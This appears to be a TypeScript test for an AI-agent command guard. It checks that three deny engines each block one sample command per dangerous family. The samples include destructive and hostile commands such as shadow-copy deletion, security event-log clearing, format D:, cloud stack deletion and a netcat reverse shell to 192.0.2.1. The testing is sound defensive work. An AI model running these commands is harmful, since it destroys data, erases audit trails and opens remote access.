/**
 * family-alignment.test.ts — 「规则族 ↔ 插件 detector 族」对齐（2026-12-04 审计的结构缺口）
 *
 * 为什么需要：插件不读规则表，每加一族要手写一个 detector。审计实测过多条「ps1 deny / 插件 allow」
 * （`reg delete`、`bcdedit /delete`、`takeown`、`icacls /grant`、`certutil`、`shutdown`、`docker --privileged`…），
 * 而当时**没有任何测试**能把这种单端漂移照出来 —— 只有人手一条条比对才发现。
 *
 * 本测试对每族给一条代表命令，要求**三面同时 deny**：
 *   1) 单源 `defaultDenyRules()`（DSH / 安装器读的规则表）
 *   2) ps1 引擎（Windows 上所有已接线 Agent 走它）
 *   3) OpenCode 插件（从仓内源码提取的纯核心）
 * 任一面放行即红，并点名是哪一族、哪一面。
 *
 * 边界（如实声明）：本测试只覆盖**命令文本**能判定的族。靠「读被解释器执行的脚本内容」发现的族
 * （`.NET Delete()` / `fs-extra remove` 之类）由 `hook-rules-test` 的夹具与插件 SCRIPT_INDIRECTION
 * 用例负责，不在这里重复。
 */
import assert from "node:assert/strict";
import { existsSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { join } from "node:path";
import test from "node:test";

import { defaultDenyRules } from "../../packages/installer/src/deploy.ts";
import { extractPureCore } from "../adapter/opencode-guard-extract.ts";

const HERE = import.meta.dirname;
const REPO = join(HERE, "..", "..");
const PS1 = join(REPO, "assets", "hooks", "dangerous-commands.ps1");
const POWERSHELL = join(process.env.SystemRoot ?? "C:\\Windows", "System32", "WindowsPowerShell", "v1.0", "powershell.exe");
// ps1 引擎与 Windows PowerShell 只存在于 Windows。ubuntu / macOS 的 CI 作业照跑会 ENOENT，
// 那不是规则缺口 —— 显式 skip 并说明原因，别把「跑不了」混成「通过」或「失败」。
const WINDOWS_ONLY = process.platform === "win32" ? false : "windows-only: 需要 ps1 引擎与 Windows PowerShell";

type Sample = { family: string; cmd: string };

// 每族一条代表命令。可选名字（`alias`）指向同一族，避免一个族只钉一种拼法。
const SAMPLES: Sample[] = [
  { family: "reg delete", cmd: "reg delete HKCU\\Software\\Foo /f" },
  { family: "bcdedit /delete", cmd: "bcdedit /delete {current}" },
  { family: "takeown /f", cmd: "takeown /f C:\\Windows\\System32\\drivers\\etc\\hosts" },
  { family: "icacls /grant", cmd: "icacls C:\\tools /grant Everyone:F" },
  { family: "certutil -decode", cmd: "certutil -decode a.b64 b.exe" },
  { family: "shutdown /s", cmd: "shutdown /s /t 0" },
  { family: "Restart-Computer", cmd: "Restart-Computer -Force" },
  { family: "docker run --privileged", cmd: "docker run --privileged -v /:/host alpine sh" },
  // B5：动态取 API 名（`ctypes.windll.shell32['SHFileOperationW']`），B2 的「名 + 括号」判据抓不到
  { family: "ctypes 字典取 API 名", cmd: "python -c \"import ctypes; f=ctypes.windll.shell32['SHFileOperationW']; f(0)\"" },
  // B6：不是删除动词、但同样不可逆丢数据
  { family: "vssadmin 删卷影", cmd: "vssadmin delete shadows /all /quiet" },
  { family: "wbadmin 删备份", cmd: "wbadmin delete catalog -quiet" },
  { family: "robocopy /MIR", cmd: "robocopy C:\\tmp\\empty D:\\data /MIR" },
  { family: "rsync --delete", cmd: "rsync -a --delete /tmp/empty/ /data/" },
  // 2026-12-05：云与 IaC（三引擎差分缺口）
  { family: "terraform destroy", cmd: "terraform destroy" },
  { family: "aws s3 rb", cmd: "aws s3 rb s3://bucket --force" },
  { family: "gcloud projects delete", cmd: "gcloud projects delete p --quiet" },
  { family: "az group delete", cmd: "az group delete -n rg --yes" },
  // 2026-12-05：系统服务 / 取证 / 进程 / 发布 / 取回执行
  { family: "sc delete", cmd: "sc delete MyService" },
  { family: "systemctl disable", cmd: "systemctl disable nginx" },
  { family: "wevtutil cl", cmd: "wevtutil cl Security" },
  { family: "killall -9", cmd: "killall -9 node" },
  { family: "npm publish", cmd: "npm publish" },
  { family: "nc -e", cmd: "nc -e cmd.exe 192.0.2.1 4444" },
  // 2026-12-05：包装壳内层删除（OpenCode 插件曾在 cmd /c 上漏拦）
  { family: "cmd /c del", cmd: 'cmd /c "del /f /q C:\\tmp\\x"' },
  { family: "cmd /c rd", cmd: 'cmd /c "rd /s /q C:\\tmp\\x"' },
  { family: "powershell -Command Remove-Item", cmd: 'powershell -Command "Remove-Item -LiteralPath C:\\tmp\\x -Force"' },
  { family: "bash -c rm", cmd: 'bash -c "rm -rf /tmp/x"' },
  // 2026-12-05 第二波差分：DB / disk / cloud
  { family: "DROP TABLE", cmd: 'mysql -e "DROP TABLE users"' },
  { family: "mongo collection drop", cmd: 'mongo --eval "db.users.drop()"' },
  { family: "format drive", cmd: "format D:" },
  { family: "aws cfn delete-stack", cmd: "aws cloudformation delete-stack --stack-name app" },
  { family: "aws rds delete-db-instance", cmd: "aws rds delete-db-instance --db-instance-identifier db --skip-final-snapshot" },
  { family: "aws dynamodb delete-table", cmd: "aws dynamodb delete-table --table-name t" },
  { family: "az resource delete", cmd: "az resource delete --ids /subscriptions/x" },
];

function singleSourceDenies(cmd: string): boolean {
  return defaultDenyRules().some((re) => new RegExp(re, "i").test(cmd));
}

function ps1Denies(cmd: string): boolean {
  const r = spawnSync(POWERSHELL, ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", PS1, "-Cmd", cmd], {
    encoding: "utf8",
    timeout: 60000,
  });
  // 2026-12-04 实测教训：某些载荷（例如带 `http://` 的 certutil 下载形态）会让本机的
  // Defender/ASR 直接拒绝创建进程（spawnSync EPERM），此时 stdout 为空 —— 旧写法把它当成
  // 「引擎放行」，于是测试报出一条假的规则缺口。spawn 失败必须显式失败，不能当成 allow。
  if (r.error || r.status === null) {
    throw new Error(`无法启动 ps1 引擎（cmd: ${cmd}）：${r.error ?? "status=null"}`);
  }
  return /"permissionDecision"\s*:\s*"deny"/.test(`${r.stdout ?? ""}${r.stderr ?? ""}`);
}

test("每个规则族在 单源 / ps1 / 插件 三面都必须 deny（单端漏拦即红）", { skip: WINDOWS_ONLY }, async () => {
  assert.ok(existsSync(PS1), `找不到 ps1 引擎: ${PS1}`);
  const core = await extractPureCore();
  const misses: string[] = [];
  for (const { family, cmd } of SAMPLES) {
    const single = singleSourceDenies(cmd);
    const ps1 = ps1Denies(cmd);
    const plugin = core.analyzeCommand(cmd).blocked;
    if (!single) misses.push(`${family}: 单源 defaultDenyRules() 没有判据（cmd: ${cmd}）`);
    if (!ps1) misses.push(`${family}: ps1 引擎放行（cmd: ${cmd}）`);
    if (!plugin) misses.push(`${family}: 插件 detector 放行（cmd: ${cmd}）`);
  }
  assert.equal(misses.length, 0, `跨面漏拦 ${misses.length} 处：\n- ${misses.join("\n- ")}`);
});
